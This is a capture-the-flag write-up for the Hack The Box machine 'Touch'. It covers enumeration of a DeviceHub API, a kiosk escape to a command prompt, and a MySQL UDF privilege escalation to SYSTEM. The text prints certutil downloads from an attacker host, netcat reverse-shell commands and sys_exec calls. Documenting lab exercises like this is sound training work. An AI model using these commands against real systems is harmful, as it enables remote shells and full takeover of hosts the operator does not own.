# Hack The Box: Touch — Write-up

| | |
|---|---|
| **Platform** | Hack The Box |
| **Machine** | Touch |
| **Operating system** | Windows |
| **Key techniques** | Web endpoint enumeration, device credential exposure, kiosk escape, credential discovery, MySQL UDF privilege escalation |

## TL;DR

I enumerated a Windows host exposing RDP, WinRM, and a DeviceHub web interface on port `8443`. An unauthenticated status endpoint returned a device serial that also worked as the DeviceHub password. The dashboard exposed kiosk credentials, which gave me RDP access. I interrupted a passport scan through the device controls and used the resulting support dialog to open a command prompt outside the kiosk application. A readable batch file contained MySQL root credentials, and the MySQL plugin directory was writable by authenticated users. I placed a UDF library in that directory and used `sys_exec` to obtain a shell running as `NT AUTHORITY\SYSTEM`.

## Reconnaissance

I connected to the lab VPN and checked whether the target responded to ICMP.

```bash
ping -c4 <TARGET_IP>
```

All four probes returned. I then used RustScan with Nmap service detection.

```bash
rustscan -a <TARGET_IP> -- -sV
```

| Port | Service | Significance |
|---|---|---|
| `135` | MSRPC | Windows RPC endpoint |
| `3389` | RDP | Remote graphical login |
| `5985` | WinRM | Remote Windows management |
| `8443` | HTTP | Nexion DeviceHub interface |

![RustScan running against the lab host](images/01-rustscan.png)
*Figure 1 – Initial port-scanning workflow.*

## Web Enumeration

The service on `8443` exposed a login form. I started with directory discovery using my `hyperdirb_v3.py` scanner.

```bash
python3 hyperdirb_v3.py http://<TARGET_IP>:8443 /usr/share/wordlists/dirb/common.txt
```

The scan returned `/login` with `200 OK` and `/api` with `403 Forbidden`. I used Burp Suite to intercept a `POST /login` request and tested an SQL injection string in the password parameter. The response remained unchanged, so I did not pursue that input further.

I then focused on API paths. My initial scan of `/api/FUZZ` found nothing, so I created a small wordlist containing endpoint names such as `status`, `device`, `staff`, and `badge` and tested it with FFUF.

```bash
ffuf -w my_api_list.txt -u http://<TARGET_IP>:8443/api/FUZZ
```

The `status` path returned `200 OK`, unlike paths that redirected to the login page. My own scanner did not report that endpoint in the equivalent custom-wordlist run.

![API endpoint fuzzing](images/02-endpoint-fuzzing.png)
*Figure 2 – Testing candidate API paths.*

I requested the endpoint directly in Burp Repeater.

```http
GET /api/status HTTP/1.1
Host: <TARGET_IP>:8443
```

```json
{
  "device": "Nexion DeviceHub DH-100",
  "serial": "<REDACTED>",
  "firmware": "1.4.2",
  "status": "online",
  "uptime": 61576
}
```

The endpoint returned device details without authentication. I entered the reported serial number into the DeviceHub login form and gained access to the dashboard. The dashboard exposed credentials for the Windows kiosk account.

![DeviceHub authentication page](images/03-devicehub-login.png)
*Figure 3 – Nexion DeviceHub login interface.*

## Initial Access: Kiosk Session

I connected to RDP using the kiosk account.

```bash
xfreerdp /v:<TARGET_IP>:3389 /u:KioskUser /p:'<REDACTED>' /cert:ignore /dynamic-resolution
```

Inside the kiosk application, I selected a language, entered the booking reference and surname obtained during the lab, and advanced to the document-scanning stage. I used the DeviceHub controls to power on the scanner, initiated **SCAN PASSPORT**, and powered the scanner off while the scan was in progress. The kiosk produced an error dialog with a support link.

![Scanner error dialog](images/04-scanner-error.png)
*Figure 4 – The interrupted scanner workflow opened an error dialog.*

I followed the link into Microsoft Edge. From Edge, I used `Ctrl+O` and entered the Windows command interpreter path in the file picker:

```text
C:\Windows\System32\cmd.exe
```

This opened a command prompt as `KioskUser`, giving me access outside the restricted kiosk interface.

![Command prompt launched from the kiosk](images/05-kiosk-command-prompt.png)
*Figure 5 – Command prompt access after leaving the kiosk workflow.*

I read the user flag from `C:\Users\KioskUser\Desktop\user.txt`.

## Shell Access and Local Enumeration

To work from my Kali terminal, I served `nc.exe` over HTTP and started a listener.

```bash
cd /usr/share/windows-resources/binaries
python3 -m http.server 6666
```

```bash
nc -lvnp 4444
```

From the Windows command prompt, I downloaded the executable and connected back to the listener.

```text
certutil -urlcache -split -f http://<ATTACKER_IP>:6666/nc.exe n.exe
n.exe -e cmd.exe <ATTACKER_IP> 4444
```

I enumerated the kiosk application's files and the HTB Airways data directory.

```text
type "C:\Program Files\HTB Airways\Kiosk\packages\backend\src\database\index.ts"
dir "C:\ProgramData\HTB Airways\" /s /b
type "C:\ProgramData\HTB Airways\refresh-dates.bat"
type "C:\ProgramData\HTB Airways\db-config.ini"
```

The batch file contained a MySQL command using the `root` account with a password embedded in the command line. Reading `db-config.ini` returned `Access is denied`, but the batch file already provided a working credential.

I located the MySQL executable and authenticated as the database root user.

```text
dir /s /b C:\mysql*.exe 2>nul
C:\MySQL\bin\mysql.exe -u root -p"<REDACTED>" -h 127.0.0.1 -P 3306 -e "SHOW DATABASES;"
```

The query returned databases including `htb_airways`, `nexion_devices`, `mysql`, and `information_schema`.

## Privilege Escalation: MySQL UDF

I checked the MySQL plugin directory and its Windows access-control list.

```text
C:\MySQL\bin\mysql.exe -u root -p"<REDACTED>" -e "SHOW VARIABLES LIKE 'plugin_dir';"
icacls "C:\MySQL\lib\plugin"
```

MySQL reported `C:\MySQL\lib\plugin\` as the plugin directory. The ACL included `NT AUTHORITY\Authenticated Users:(I)(M)`, granting modify access. This made it possible to place a DLL in the directory from the kiosk user's Windows session.

![MySQL plugin directory permissions](images/06-mysql-plugin-permissions.png)
*Figure 6 – The plugin directory allowed authenticated users to modify files.*

I copied the 64-bit `lib_mysqludf_sys` library from my Kali installation into a local directory and started an HTTP server.

```bash
mkdir -p ~/htb/touch && cd ~/htb/touch
cp /usr/share/metasploit-framework/data/exploits/mysql/lib_mysqludf_sys_64.dll .
python3 -m http.server 6666
```

![Preparing the UDF library](images/07-udf-preparation.png)
*Figure 7 – Preparing the MySQL UDF DLL on Kali.*

![Serving the UDF library](images/08-payload-server.png)
*Figure 8 – HTTP server used to transfer the DLL.*

From Windows, I downloaded the DLL into MySQL's plugin directory.

```text
certutil -urlcache -split -f http://<ATTACKER_IP>:6666/lib_mysqludf_sys_64.dll C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll
dir C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll
```

The transfer completed successfully, and the file listing confirmed the DLL was present. I registered the `sys_exec` function against the library.

```text
C:\MySQL\bin\mysql.exe -u root -p"<REDACTED>" -e "CREATE FUNCTION sys_exec RETURNS INTEGER SONAME 'lib_mysqludf_sys_64.dll';"
```

I started a second listener on port `8888` and invoked `sys_exec` to launch another reverse shell.

```bash
nc -lvnp 8888
```

```text
C:\MySQL\bin\mysql.exe -u root -p"<REDACTED>" -e "SELECT sys_exec('C:\\Users\\KioskUser\\Downloads\\n.exe <ATTACKER_IP> 8888 -e cmd.exe');"
```

The listener received a connection. I checked the new shell's security context:

```text
C:\MySQL\data>whoami
nt authority\system
```

The UDF executed commands in the MySQL service's security context, which was `NT AUTHORITY\SYSTEM` on this host. I then read `C:\Users\Administrator\Desktop\root.txt`.

## Flags

| Objective | Result |
|---|---|
| User flag | `HTB{REDACTED}` |
| Root flag | `HTB{REDACTED}` |

Both objectives were completed. The escalation depended on three conditions together: an exposed database credential, a writable MySQL plugin directory, and a MySQL service running with SYSTEM privileges.
